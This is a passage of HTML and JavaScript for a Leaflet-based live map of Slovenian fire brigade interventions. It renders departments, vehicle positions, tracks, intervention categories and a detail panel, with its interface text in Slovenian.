          <button class="icon-btn" id="btnComboFit" style="padding:4px 9px;font-size:11px">⌖ Slovenija</button>
        </div>
      </div>
      <div class="cat-legend">
        <span class="cat-lg"><span class="cat-sq" style="background:#f43f5e"></span>POŽAR</span>
        <span class="cat-lg"><span class="cat-sq" style="background:#eab308"></span>PROMETNA</span>
        <span class="cat-lg"><span class="cat-sq" style="background:#6366f1"></span>REŠEVANJE</span>
        <span class="cat-lg"><span class="cat-sq" style="background:#3b82f6"></span>NARAVNA</span>
        <span class="cat-lg"><span class="cat-sq" style="background:#a855f7"></span>TEHNIČNA</span>
        <span class="cat-lg"><span class="cat-sq" style="background:#14b8a6"></span>GORSKA</span>
        <span class="cat-lg"><span class="cat-sq" style="background:#ec4899"></span>AED/NMP</span>
        <span class="cat-lg"><span class="cat-sq" style="background:#64748b"></span>OSTALO</span>
      </div>
    <div id="comboPanel">
      <div class="c-head">
        <div class="c-title-group">
          <span class="c-title">Združene intervencije</span>
          <span id="cCnt" style="font-size:11px;color:var(--muted);font-family:var(--mono)">0</span>
        </div>
        <div class="c-filters">
          <span class="pill on" data-cf="all">Vsi viri</span>
          <span class="pill" data-cf="FireApp">FireApp</span>
          <span class="pill" data-cf="EAResponder">EAResponder</span>
          <span class="pill" data-cf="active">Samo aktivne</span>
          <span class="pill" data-cf="today">Zgodovina Vseh</span>
        </div>
        <input type="search" id="cq" placeholder="Išči intervencijo, društvo ali naslov…" style="width:240px;margin-left:auto;padding:6px 12px">
      </div>
      <div class="c-list scroll" id="cBody"></div>
    </div>
    </div>
  </div>
  <div id="eaView"><iframe id="eaFrame"></iframe></div>
  <button id="mobOpenBtn">☰ Seznam &amp; Filtri</button>

  <div id="detail">
    <div class="d-head">
      <div>
        <div class="d-title" id="dTitle">Podrobnosti</div>
        <div class="d-sub" id="dSub"></div>
      </div>
      <button id="dClose" title="Zapri">×</button>
    </div>
    <div class="d-body scroll" id="dBody"></div>
  </div>

  <div id="toast">
    <span class="t-dot"></span>
    <div class="t-txt" id="toastTxt"></div>
    <button id="toastBtn">Pokaži</button>
  </div>

  <div id="basemapBar">
    <button class="bm-btn on" data-bm="sat">Satelit + Meje</button>
    <button class="bm-btn" data-bm="topo">Topo</button>
    <button class="bm-btn" data-bm="osm">OSM</button>
  </div>

  <div id="legend">
    <span><b>Legenda:</b></span>
    <span class="lg"><span class="sw" style="background:var(--green)"></span>≤10 min</span>
    <span class="lg"><span class="sw" style="background:var(--amber)"></span>≤1 ura</span>
    <span class="lg"><span class="sw" style="background:var(--accent);box-shadow:0 0 6px var(--accent)"></span>Intervencija</span>
    <span class="lg"><span class="sw" style="background:#60a5fa"></span>Gasilski dom</span>
    <span class="lg-sep"></span>
    <span class="lg-note">Vozila &gt; 1h skrita</span>
    <span class="lg-sep"></span>
    <span id="coords">46.1200, 14.9000</span>
  </div>
</div>

<script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
<script>
const MAX_VEHICLE_AGE = 3600; // 1 hour strict frontend cutoff

const BASEMAPS = {
  sat: L.layerGroup([
    L.tileLayer('https://server.arcgisonline.com/ArcGIS/rest/services/World_Imagery/MapServer/tile/{z}/{y}/{x}', {maxZoom:19}),
    L.tileLayer('https://services.arcgisonline.com/ArcGIS/rest/services/Reference/World_Boundaries_and_Places/MapServer/tile/{z}/{y}/{x}', {maxZoom:19})
  ]),
  topo: L.tileLayer('https://{s}.tile.opentopomap.org/{z}/{x}/{y}.png', {maxZoom:17, subdomains:'abc'}),
  osm: L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png', {maxZoom:19, subdomains:'abc'})
};

const map = L.map('map', {zoomControl:false, attributionControl:false}).setView([46.12, 14.9], 8);
L.control.zoom({position:'bottomright'}).addTo(map);
let activeBM = BASEMAPS.sat.addTo(map);

const comboMap = L.map('comboMap', {zoomControl:false, attributionControl:false}).setView([46.12, 14.9], 8);
L.control.zoom({position:'bottomright'}).addTo(comboMap);
L.layerGroup([
  L.tileLayer('https://server.arcgisonline.com/ArcGIS/rest/services/World_Imagery/MapServer/tile/{z}/{y}/{x}', {maxZoom:19}),
  L.tileLayer('https://services.arcgisonline.com/ArcGIS/rest/services/Reference/World_Boundaries_and_Places/MapServer/tile/{z}/{y}/{x}', {maxZoom:19})
]).addTo(comboMap);
const comboIvLayer = L.layerGroup().addTo(comboMap);
const comboUnitLayer = L.layerGroup().addTo(comboMap);

const cv = L.canvas({padding:0.4});
const stLayer = L.layerGroup().addTo(map),
      trLayer = L.layerGroup().addTo(map),
      unLayer = L.layerGroup().addTo(map),
      ivLayer = L.layerGroup().addTo(map),
      histLayer = L.layerGroup().addTo(map);

let ST = null, IVD = [], EAD = [], TAB = 'u', fitted = false, stHash = '', follow = null, selectedKey = null;
let uFilter = 'all', iFilter = 'all', cFilter = 'all', sortBy = 'recent', ivMapMaxAge = 7200;
let soundOn = false, seenIvIds = null, toastTimer = null;
const unitPosCache = new Map();
const comboMovingHold = new Map();
const layersOn = {units:false, tracks:true, iv:true, stations:false, labels:true};

const $ = id => document.getElementById(id);
function ageFromTe(te){ if(!te) return null; return Math.max(0, Math.floor(Date.now()/1000 - te)); }
function isFreshVehicle(te){ const a = ageFromTe(te); return a == null || a <= MAX_VEHICLE_AGE; }
function isActiveIv(it){ if(ivMapMaxAge === 0) return true; const a = ageFromTe(it.te); return a == null || a <= ivMapMaxAge; }
function isHistoryIv(it){ if(ivMapMaxAge === 0) return false; const a = ageFromTe(it.te); return a != null && a > ivMapMaxAge; }
function ageCls(a){ if(a==null) return 's'; if(a<=600) return 'g'; if(a<=3600) return 'o'; return 'r'; }
function ago(a){ if(a==null) return '—'; if(a<60) return a+'s'; if(a<3600) return Math.floor(a/60)+'m'; if(a<86400) return Math.floor(a/3600)+'h'; return Math.floor(a/86400)+'d'; }
function minAge(d){
  let m = null;
  for(const x of d.mk||[]){ const a=ageFromTe(x.te); if(a!=null&&a<=MAX_VEHICLE_AGE&&(m==null||a<m)) m=a; }
  for(const t of d.tr||[]){ const a=ageFromTe(t.te); if(a!=null&&a<=MAX_VEHICLE_AGE&&(m==null||a<m)) m=a; }
  return m;
}
function esc(s){ return String(s??'').replace(/[&<>"']/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c])); }
function ivShort(it, n=42){ const s=(it.text||it.dept||'Intervencija').trim(); return s.length>n ? s.slice(0,n)+'…' : s; }
const colByAge = {g:'#22c55e', o:'#f59e0b', r:'#94a3b8', s:'#475569'};

function haversineKm(lat1, lon1, lat2, lon2){
  const R = 6371, dLat = (lat2-lat1)*Math.PI/180, dLon = (lon2-lon1)*Math.PI/180;
  const a = Math.sin(dLat/2)**2 + Math.cos(lat1*Math.PI/180)*Math.cos(lat2*Math.PI/180)*Math.sin(dLon/2)**2;
  return R * 2 * Math.atan2(Math.sqrt(a), Math.sqrt(1-a));
}

function playAlertChime(){
  if(!soundOn) return;
  try{
    const ctx = new (window.AudioContext || window.webkitAudioContext)();
    const now = ctx.currentTime;
    [660, 880].forEach((freq, idx) => {
      const o = ctx.createOscillator(), g = ctx.createGain();
      o.type = 'sine'; o.frequency.value = freq;
      g.gain.setValueAtTime(0.001, now + idx*0.14);
      g.gain.exponentialRampToValueAtTime(0.12, now + idx*0.14 + 0.02);
      g.gain.exponentialRampToValueAtTime(0.001, now + idx*0.14 + 0.16);
      o.connect(g); g.connect(ctx.destination);
      o.start(now + idx*0.14); o.stop(now + idx*0.14 + 0.18);
    });
  }catch(e){}
}

function showToast(it){
  $('toastTxt').innerHTML = '<b>Nova intervencija: '+esc(ivShort(it, 55))+'</b>'+esc(it.dept||'');
  $('toastBtn').onclick = () => {
    $('toast').classList.remove('show');
    openIvDetail(it);
    if(it.lat!=null){ const p=[it.lat, it.lon]; map.setView(p, 15); }
  };
  $('toast').classList.add('show');
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => $('toast').classList.remove('show'), 9000);
}

map.on('mousemove', e => { $('coords').textContent = e.latlng.lat.toFixed(4)+', '+e.latlng.lng.toFixed(4); });

function fitSlovenia(){
  if(!ST){ map.setView([46.12, 14.9], 8); return; }
  const b = L.latLngBounds([]);
  for(const d of ST.departments||[]){
    for(const s of d.st||[]) b.extend([s.lat, s.lon]);
    for(const m of d.mk||[]){ if(isFreshVehicle(m.te)) b.extend([m.lat, m.lon]); }
  }
  for(const it of IVD) if(it.lat!=null) b.extend([it.lat, it.lon]);
  if(b.isValid()) map.fitBounds(b.pad(0.08));
  else map.setView([46.12, 14.9], 8);
}

function fitActiveUnits(){
  if(!ST) return;
  const b = L.latLngBounds([]);
  for(const d of ST.departments||[]){
    for(const m of d.mk||[]){ if(isFreshVehicle(m.te)) b.extend([m.lat, m.lon]); }
  }
  if(b.isValid()) map.fitBounds(b.pad(0.12));
  else fitSlovenia();
}

function collapseSideOnMobile(){ if(window.innerWidth <= 640) document.body.classList.add('side-collapsed'); }
$('sheetHandle').onclick = () => document.body.classList.add('side-collapsed');
$('mobOpenBtn').onclick = () => document.body.classList.remove('side-collapsed');

function openDeptDetail(d){
  if(!d) return;
  collapseSideOnMobile();
  const freshMk = (d.mk||[]).filter(m=>isFreshVehicle(m.te));
  const freshTr = (d.tr||[]).filter(t=>isFreshVehicle(t.te));
  const a = minAge(d);
  $('dTitle').textContent = d.name || '(brez imena)';
  $('dSub').textContent = 'Društvo · ' + (a==null ? 'trenutno miruje' : 'zadnji signal pred ' + ago(a));
  let html = '';
  if(freshMk.length){
    html += '<div class="d-sec">Aktivna vozila (≤ 1h) · '+freshMk.length+'</div>';
    for(const m of freshMk){
      const ma = ageFromTe(m.te), cls = ageCls(ma);
      html += '<div class="d-card"><div class="dc-top"><span>'+esc(m.title)+'</span><span class="tag '+cls+'">'+ago(ma)+'</span></div>'+
        '<div class="dc-meta">'+(m.speed!=null?'<span><b>'+esc(m.speed)+'</b> km/h</span>':'')+
        (m.tt?'<span>'+esc(m.tt)+'</span>':'')+
        '<span>'+m.lat.toFixed(4)+', '+m.lon.toFixed(4)+'</span></div></div>';
    }
  }else{
    html += '<div class="d-card"><div class="dc-meta">Trenutno ni aktivnih vozil v zadnji uri.</div></div>';
  }
  if(freshTr.length){
    html += '<div class="d-sec">Sledi · '+freshTr.length+'</div>';
    for(const t of freshTr){
      const ta = ageFromTe(t.te);
      html += '<div class="d-card"><div class="dc-top"><span>'+esc(t.title)+'</span><span class="tag '+ageCls(ta)+'">'+ago(ta)+'</span></div></div>';
    }
  }
  if(d.st && d.st.length){
    const s = d.st[0];
    html += '<div class="d-sec">Gasilski dom</div><div class="d-card"><div class="dc-top"><span>'+esc(s.title)+'</span></div>'+
      '<div class="d-actions"><button class="d-btn sec" onclick="window._jumpTo('+s.lat+','+s.lon+',14)">Pokaži dom</button></div></div>';
  }
  $('dBody').innerHTML = html;
  $('detail').classList.add('open');
}

function openIvDetail(it){
  if(!it) return;
  collapseSideOnMobile();
  const a = ageFromTe(it.te);
  const isHist = isHistoryIv(it);
  $('dTitle').textContent = ivShort(it, 60);
  $('dSub').textContent = (it.dept ? it.dept + ' · ' : '') + (it.time ? 'Poslano: ' + it.time : '') + (a!=null ? ' · pred '+ago(a) : '');
  const badge = isHist ? '<span class="tag s">ZGODOVINA</span>' : '<span class="tag real">INTERVENCIJA V ŽIVO</span>';
  const rows = [
    it.dept ? '<div><b>Društvo / Aktivirani:</b> '+esc(it.dept)+'</div>' : '',
    it.naslov ? '<div><b>Naslov:</b> 📍 '+esc(it.naslov)+'</div>' : '',
    it.time ? '<div><b>Čas poziva:</b> '+esc(it.time)+'</div>' : '',
    it.vrstaAlarma ? '<div><b>Vrsta / Tip:</b> '+esc(it.vrstaAlarma)+'</div>' : '',
    (it.lat!=null && it.lon!=null) ? '<div><b>Koordinate:</b> '+it.lat.toFixed(5)+', '+it.lon.toFixed(5)+(it.approx?' <span style="color:#fbbf24">(približna lokacija – gasilski dom)</span>':'')+'</div>' : '',
    it.id ? '<div><b>ID poziva:</b> '+esc(it.id)+'</div>' : ''
  ].filter(Boolean).join('');
  const html = '<div class="d-card"><div class="dc-top">'+badge+'<span class="tag '+ageCls(a)+'">'+ago(a)+'</span></div>'+
    '<div style="font-size:13px;color:#f8fafc;margin-top:6px;line-height:1.45">'+esc(it.text||'')+'</div>'+
    '<div style="margin-top:8px;padding-top:8px;border-top:1px solid var(--line);display:flex;flex-direction:column;gap:4px;font-size:11.5px;color:#cbd5e1">'+rows+'</div></div>';
  $('dBody').innerHTML = html;
  $('detail').classList.add('open');
}

$('dClose').onclick = () => { $('detail').classList.remove('open'); histLayer.clearLayers(); };
window._followUnit = (lat, lon) => { map.setView([lat, lon], Math.max(map.getZoom(), 14)); };
window._jumpTo = (lat, lon, z) => { map.setView([lat, lon], z||14); };

function renderStations(depts){
  if(!layersOn.stations){ stLayer.clearLayers(); stHash=''; return; }
  let sum=0, n=0, items=[];
  for(const d of depts){
    for(const s of d.st||[]){ sum += Math.round(s.lat*1000)+Math.round(s.lon*1000); n++; items.push(s); }
  }
  const key = n+':'+sum;
  if(key === stHash) return;
  stHash = key;
  stLayer.clearLayers();
  for(const s of items){
    L.circleMarker([s.lat, s.lon], {renderer:cv, radius:2.4, color:'#1e3a5f', fillColor:'#60a5fa', fillOpacity:.65, weight:0.5})
      .bindTooltip(esc(s.title), {direction:'top'}).addTo(stLayer);
  }
}

function renderUnits(depts){
  unLayer.clearLayers(); trLayer.clearLayers();
  const maxU = uFilter==='10m' ? 600 : (uFilter==='1h' ? 3600 : MAX_VEHICLE_AGE);
  for(const d of depts){
    if(uFilter === 'tracks' && !(d.tr && d.tr.some(t=>isFreshVehicle(t.te)))) continue;
    if(layersOn.tracks){
      for(const t of d.tr||[]){
        if(!t.pts||!t.pts.length || !isFreshVehicle(t.te)) continue;
        const a = ageFromTe(t.te);
        if((uFilter==='10m'||uFilter==='1h') && (a==null || a>maxU)) continue;
        const col = (a!=null&&a<=600)?'#22c55e':'#38bdf8';
        L.polyline(t.pts, {renderer:cv, color:col, weight:7, opacity:.16}).addTo(trLayer);
        L.polyline(t.pts, {renderer:cv, color:col, weight:3, opacity:.9}).addTo(trLayer);
        const p = t.pts[t.pts.length-1];
        L.circleMarker(p, {renderer:cv, radius:5.5, color:'#060a11', weight:1.5, fillColor:col, fillOpacity:1})
          .bindPopup('<div class="pop"><div class="pt">'+esc(t.title)+'</div><div class="pm">'+esc(d.name)+'</div><div class="pgrid"><span class="tag '+ageCls(a)+'">pred '+ago(a)+'</span><span>Sled</span></div></div>').addTo(trLayer);
      }
    }
    if(uFilter !== 'tracks'){
      for(const m of d.mk||[]){
        if(!isFreshVehicle(m.te)) continue;
        const a = ageFromTe(m.te), cls = ageCls(a);
        if((uFilter==='10m'||uFilter==='1h') && (a==null || a>maxU)) continue;
        const uKey = (d.did||d.name)+':'+(m.id||m.title);
        const prev = unitPosCache.get(uKey);
        let spd = (m.speed != null && m.speed !== '') ? Number(m.speed) : null;
        if((spd == null || spd === 0) && prev && m.te && prev.te && m.te > prev.te && (m.te - prev.te) <= 180){
          const distKm = haversineKm(prev.lat, prev.lon, m.lat, m.lon);
          if(distKm > 0.015){
            spd = Math.round(distKm / ((m.te - prev.te) / 3600));
          }
        }
        // Če sloj vseh vozil ni vklopljen, prikažemo vozilo samo, če se premika (spd > 0) IN je fix svež (<= 120s)
        const isMovingLive = (spd != null && !isNaN(spd) && spd > 0 && a != null && a <= 120);
        if(!layersOn.units && !isMovingLive){
          unitPosCache.set(uKey, {lat:m.lat, lon:m.lon, te:m.te, speed:spd});
          continue;
        }
        const lblParts = [];
        if(spd != null && !isNaN(spd)) lblParts.push('<span class="sp" style="'+(spd>3?'color:#4ade80;font-weight:800':'')+'">'+esc(spd)+' km/h</span>');
        if(a!=null) lblParts.push(ago(a));
        const lbl = (layersOn.labels && lblParts.length)
          ? '<div class="veh-lbl '+cls+'">'+lblParts.join(' · ')+'</div>'
          : '';
        const icon = L.divIcon({
          className:'',
          html:'<div class="veh-wrap"><div class="veh-pin '+cls+'"><span class="v-dot"></span></div>'+lbl+'</div>',
          iconSize:[18,18], iconAnchor:[9,9]
        });
        const ttHtml = '<div class="tt-card"><div class="tt-h">'+esc(m.title)+'</div><div class="tt-sub">'+esc(d.name)+'</div>'+
          '<div class="tt-row"><span class="tag '+cls+'">pred '+ago(a)+'</span>'+
          (spd!=null && !isNaN(spd) ? '<span><b>'+esc(spd)+'</b> km/h</span>' : '')+
          (m.tt ? '<span class="tt-sub">'+esc(m.tt)+'</span>' : '')+'</div></div>';
        const popHtml = '<div class="pop"><div class="pt">'+esc(m.title)+'</div><div class="pm">'+esc(d.name)+'</div>'+
          '<div class="pgrid"><span class="tag '+cls+'">pred '+ago(a)+'</span>'+
          (spd!=null && !isNaN(spd) ? '<span><b>'+esc(spd)+'</b> km/h</span>' : '')+
          (m.tt ? '<span class="pm">'+esc(m.tt)+'</span>' : '')+'</div></div>';
        const startLat = prev ? prev.lat : m.lat, startLon = prev ? prev.lon : m.lon;
        const mk = L.marker([startLat, startLon], {icon})
          .bindTooltip(ttHtml, {direction:'top', offset:[0,-14], opacity:1})
          .bindPopup(popHtml)
          .on('click', () => { openDeptDetail(d); }).addTo(unLayer);
        if(prev && (Math.abs(prev.lat - m.lat) > 1e-5 || Math.abs(prev.lon - m.lon) > 1e-5)){
          const t0 = performance.now(), dur = 1000;
          const anim = (now) => {
            const p = Math.min(1, (now - t0) / dur);
            mk.setLatLng([startLat + (m.lat - startLat)*p, startLon + (m.lon - startLon)*p]);
            if(p < 1) requestAnimationFrame(anim);
          };
          requestAnimationFrame(anim);
        }
        unitPosCache.set(uKey, {lat:m.lat, lon:m.lon, te:m.te, speed:spd});
      }
    }
  }
}

function renderIv(){
  ivLayer.clearLayers();
  if(!layersOn.iv) return;
  const showHist = (TAB === 'h') || (TAB === 'u' && uFilter === 'history');
  for(const it of IVD){
    if(showHist){
      if(!isHistoryIv(it)) continue;
    }else{
      if(!isActiveIv(it)) continue;
    }
    if(it.lat==null||it.lon==null) continue;
    const a = ageFromTe(it.te);
    if(!showHist && TAB === 'u'){
      if(uFilter==='10m' && (a==null || a>600)) continue;
      if(uFilter==='1h' && (a==null || a>3600)) continue;
    }
    const shortTxt = ivShort(it, 36);
    const isOld = (a != null && a > 1800);
    const lbl = layersOn.labels ? '<div class="iv-lbl'+(isOld?' old':'')+'" style="max-width:210px">'+esc(shortTxt)+'</div>' : '';
    const icon = L.divIcon({
      className:'',
      html:'<div class="iv-wrap"><div class="iv-pin'+(isOld?' old':'')+'"><span class="ring"></span><span class="core"><svg width="11" height="11" viewBox="0 0 24 24" fill="currentColor"><path d="M12 2c.5 3.5 3 5.5 3 9a3 3 0 1 1-6 0c0-1.6.7-3 1.5-4.2C8.2 8.2 7 10.6 7 13a5 5 0 0 0 10 0c0-4.2-2.5-7.4-5-11z"/></svg></span></div>'+lbl+'</div>',
      iconSize:[38,38], iconAnchor:[19,19]
    });
    const ttHtml = '<div class="tt-card"><div class="tt-h" style="color:#ff8da1">'+esc(ivShort(it, 65))+'</div>'+
      '<div class="tt-sub">'+esc(it.dept||'')+(it.time?' · '+esc(it.time):'')+(a!=null?' · pred '+ago(a):'')+'</div>'+
      (it.naslov?'<div class="tt-sub" style="margin-top:2px">📍 '+esc(it.naslov)+'</div>':'')+
      (it.approx?'<div class="tt-sub" style="color:#fbbf24;margin-top:2px">⚠ Približna lokacija (gasilski dom)</div>':'')+'</div>';
    L.marker([it.lat, it.lon], {icon})
      .bindTooltip(ttHtml, {direction:'top', offset:[0,-18], opacity:1})
      .bindPopup('<div class="pop"><div class="pt">'+esc(ivShort(it, 65))+'</div><div class="pm">'+esc(it.dept||'')+(it.time?' · '+esc(it.time):'')+'</div><div style="margin-top:5px">'+esc(it.text||'')+'</div>'+(it.naslov?'<div class="pm">'+esc(it.naslov)+'</div>':'')+'<div style="margin-top:6px;color:#ff5c77;font-weight:700">INTERVENCIJA</div></div>')
      .on('click', () => { openIvDetail(it); }).addTo(ivLayer);
  }
}

function renderMap(){
  if(!ST) return;
  const depts = ST.departments||[];
  renderStations(depts); renderUnits(depts); renderIv();
  if(!fitted){ fitted = true; fitSlovenia(); }
}

function renderList(){
  if(!ST){ $('list').innerHTML='<div id="empty">Nalagam podatke iz celotne Slovenije…</div>'; return; }
  const q = ($('q').value||'').trim().toLowerCase();
  $('qClear').style.display = q ? 'block' : 'none';

  if(TAB === 'u'){
    let arr = (ST.departments||[]).slice();
    if(uFilter === 'active') arr = arr.filter(d => (d.mk&&d.mk.some(m=>isFreshVehicle(m.te)))||(d.tr&&d.tr.some(t=>isFreshVehicle(t.te))));
    else if(uFilter === '10m') arr = arr.filter(d => { const a=minAge(d); return a!=null && a<=600; });
    else if(uFilter === '1h') arr = arr.filter(d => { const a=minAge(d); return a!=null && a<=3600; });
    else if(uFilter === 'tracks') arr = arr.filter(d => d.tr && d.tr.some(t=>isFreshVehicle(t.te)));

    if(q){
      arr = arr.filter(d =>
        (d.name||'').toLowerCase().includes(q) ||
        (d.mk||[]).some(m => (m.title||'').toLowerCase().includes(q))
      );
    }

    arr.sort((a,b) => {
      if(sortBy === 'name') return (a.name||'').localeCompare(b.name||'');
      if(sortBy === 'units') return ((b.mk||[]).length - (a.mk||[]).length) || (a.name||'').localeCompare(b.name||'');
      const am = minAge(a), bm = minAge(b);
      return (am==null?1e15:am) - (bm==null?1e15:bm) || (a.name||'').localeCompare(b.name||'');
    });

    $('cnt').textContent = arr.length + ' društev';
    if(!arr.length){ $('list').innerHTML='<div id="empty">Ni ustreznih društev za izbrane filtre.</div>'; return; }

    const activeIvs = IVD.filter(isActiveIv);
    let pinHtml = '';
    if(!q && activeIvs.length){
      pinHtml += '<div class="sec-pin"><span>Aktivne intervencije ('+activeIvs.length+')</span><button id="btnAllIv">Prikaži vse →</button></div>';
      pinHtml += activeIvs.slice(0, 3).map(it => {
        const a = ageFromTe(it.te);
        return '<div class="row iv-card" data-pin-iv="'+esc(it.id)+'"><div class="bar" style="background:var(--accent)"></div>'+
          '<div class="main"><div class="nm">'+(it.lat!=null?'📍 ':'')+esc(ivShort(it, 48))+' <span class="tag real">V ŽIVO</span></div>'+
          '<div class="meta"><span>'+esc(it.dept||'')+'</span><span>'+esc(it.time||'')+'</span><span class="tag '+ageCls(a)+'">'+ago(a)+'</span></div></div></div>';
      }).join('');
    }

    const shown = arr.slice(0, 300);
    $('list').innerHTML = pinHtml + shown.map(d => {
      const a = minAge(d), cls = ageCls(a);
      const freshMk = (d.mk||[]).filter(m=>isFreshVehicle(m.te));
      const ntr = (d.tr||[]).filter(t=>isFreshVehicle(t.te)).length;
      const label = a==null ? 'miruje' : ago(a);
      const sel = selectedKey === ('u:'+d.name) ? ' sel' : '';
      const vPrev = freshMk.slice(0, 3).map(m => '<span class="vchip">'+esc(m.title)+(m.speed!=null?' · '+m.speed+' km/h':'')+'</span>').join('');
      return '<div class="row'+sel+'" data-nm="'+esc(d.name)+'"><div class="bar" style="background:'+colByAge[cls]+'"></div>'+
        '<div class="main"><div class="nm">'+esc(d.name||'(brez imena)')+'</div>'+
        '<div class="meta"><span class="tag '+cls+'">'+label+'</span>'+
        (freshMk.length ? '<span>'+freshMk.length+' '+(freshMk.length===1?'enota':(freshMk.length<5?'enote':'enot'))+'</span>' : '')+
        (ntr ? '<span>'+ntr+' '+(ntr===1?'sled':'sledi')+'</span>' : '')+
        (d.ok===false ? '<span style="color:#ff7d90">zastarelo</span>' : '')+'</div>'+
        (vPrev ? '<div class="veh-prev">'+vPrev+'</div>' : '')+'</div></div>';
    }).join('') + (arr.length>300 ? '<div id="empty">Prikazanih prvih 300 od '+arr.length+' — zožite iskanje</div>' : '');

    if($('btnAllIv')) $('btnAllIv').onclick = () => switchTab('i');
    $('list').querySelectorAll('[data-pin-iv]').forEach(el => {
      el.onclick = () => {
        const it = IVD.find(x => String(x.id) === String(el.dataset.pinIv));
        if(!it) return;
        openIvDetail(it);
        if(it.lat!=null){ const p=[it.lat, it.lon]; map.setView(p, 15); }
      };
    });

    $('list').querySelectorAll('.row[data-nm]').forEach(el => {
      el.onclick = () => {
        const nm = el.dataset.nm;
        selectedKey = 'u:'+nm;
        $('list').querySelectorAll('.row').forEach(r => r.classList.remove('sel'));
        el.classList.add('sel');
        const d = (ST.departments||[]).find(x => x.name === nm);
        if(!d) return;
        openDeptDetail(d);
        const freshMk = (d.mk||[]).filter(m=>isFreshVehicle(m.te));
        if(freshMk.length){ const p=[freshMk[0].lat, freshMk[0].lon]; map.setView(p, 14); }
        else if(d.st&&d.st.length){ map.setView([d.st[0].lat, d.st[0].lon], 13); }
      };
    });
  } else {
    const isHist = (TAB === 'h');
    let arr = IVD.filter(it => isHist ? isHistoryIv(it) : isActiveIv(it));
    if(iFilter === 'geo') arr = arr.filter(it => it.lat!=null && it.lon!=null);
    if(q){
      arr = arr.filter(it => ((it.dept||'')+' '+(it.text||'')+' '+(it.naslov||'')).toLowerCase().includes(q));
    }
    $('cnt').textContent = arr.length + (isHist ? ' v zgodovini' : ' intervencij');
    if(!arr.length){
      $('list').innerHTML='<div id="empty">'+(isHist ? 'Ni starejših intervencij v zgodovini.' : 'Trenutno ni aktivnih intervencij.')+'</div>';
      return;
    }

    $('list').innerHTML = arr.map(it => {
      const a = ageFromTe(it.te);
      const pin = (it.lat!=null) ? '📍 ' : '';
      const sel = selectedKey === (TAB+':'+it.id) ? ' sel' : '';
      const badge = isHist ? '<span class="tag s">ZGODOVINA</span>' : '<span class="tag real">V ŽIVO</span>';
      const barCol = isHist ? 'var(--amber)' : 'var(--accent)';
      return '<div class="row'+sel+'" data-iv="'+esc(it.id)+'"><div class="bar" style="background:'+barCol+'"></div>'+
        '<div class="main"><div class="nm">'+pin+esc(ivShort(it, 52))+' '+badge+'</div>'+
        '<div class="meta"><span>'+esc(it.dept||'')+'</span><span>'+esc(it.time||'')+'</span><span class="tag '+ageCls(a)+'">'+ago(a)+'</span></div>'+
        (it.naslov ? '<div style="color:var(--muted);font-size:11px;margin-top:2px">📍 '+esc(it.naslov)+'</div>' : '')+'</div></div>';
    }).join('');

    $('list').querySelectorAll('.row[data-iv]').forEach(el => {
      el.onclick = () => {
        const id = el.dataset.iv;
        selectedKey = TAB+':'+id;
        $('list').querySelectorAll('.row').forEach(r => r.classList.remove('sel'));
        el.classList.add('sel');
        const it = IVD.find(x => String(x.id) === String(id));
        if(!it) return;
        histLayer.clearLayers();
        openIvDetail(it);
        if(it.lat!=null){
          const p=[it.lat, it.lon];
          if(isHist){
            L.circleMarker(p, {renderer:cv, radius:9, color:'#fbbf24', weight:2.5, fillColor:'#f59e0b', fillOpacity:0.85})
              .bindTooltip(esc(it.dept)+' (zgodovina)', {direction:'top'}).addTo(histLayer);
          }
          map.setView(p, 15);
        }
      };
    });
  }
}

function renderStats(){
  if(!ST) return;
  const s = ST.stats||{};
  const activeIv = IVD.filter(isActiveIv).length;
  const histIv = IVD.filter(isHistoryIv).length;
  $('s_depts').textContent = s.departments ?? '–';
  $('s_units').textContent = s.units ?? '–';
  $('s_active').textContent = s.active_depts ?? '–';
  $('s_iv').textContent = activeIv;
  $('s_trk').textContent = s.tracks ?? '–';
  $('b_u').textContent = s.departments ?? 0;
  $('b_i').textContent = activeIv;
  $('b_h').textContent = histIv;
  $('chip_iv').classList.toggle('hot', activeIv > 0);
  const pct = s.departments ? Math.min(100, Math.round((s.updated/s.departments)*100)) : 0;
  $('pfill').style.width = pct + '%';
  $('ptxt').textContent = 'osveženo ' + (s.updated||0) + ' / ' + (s.departments||0) + ' društev (' + pct + '%)';
}

const CATS = {
  pozar:    {lbl:'POŽAR',     col:'#f43f5e', svg:'<svg width="13" height="13" viewBox="0 0 24 24" fill="currentColor"><path d="M12 2c.5 3.5 3 5.5 3 9a3 3 0 1 1-6 0c0-1.6.7-3 1.5-4.2C8.2 8.2 7 10.6 7 13a5 5 0 0 0 10 0c0-4.2-2.5-7.4-5-11z"/></svg>'},
  prometna: {lbl:'PROMETNA',  col:'#eab308', svg:'<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2"><path d="M5 17h14v-5l-2-5H7l-2 5v5z"/><circle cx="7.5" cy="17" r="1.5"/><circle cx="16.5" cy="17" r="1.5"/></svg>'},
  aed:      {lbl:'AED/NMP',   col:'#ec4899', svg:'<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3"><polyline points="2 12 6 12 9 4 15 20 18 12 22 12"/></svg>'},
  resevanje:{lbl:'REŠEVANJE', col:'#6366f1', svg:'<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2"><circle cx="12" cy="12" r="9"/><circle cx="12" cy="12" r="3"/></svg>'},
  tehnicna: {lbl:'TEHNIČNA',  col:'#a855f7', svg:'<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2"><path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/></svg>'},
  naravna:  {lbl:'NARAVNA',   col:'#3b82f6', svg:'<svg width="13" height="13" viewBox="0 0 24 24" fill="currentColor"><path d="M12 2.69l5.66 5.66a8 8 0 1 1-11.31 0z"/></svg>'},
  gorska:   {lbl:'GORSKA',    col:'#14b8a6', svg:'<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2"><path d="M8 3l4 8 5-5 5 15H2L8 3z"/></svg>'},
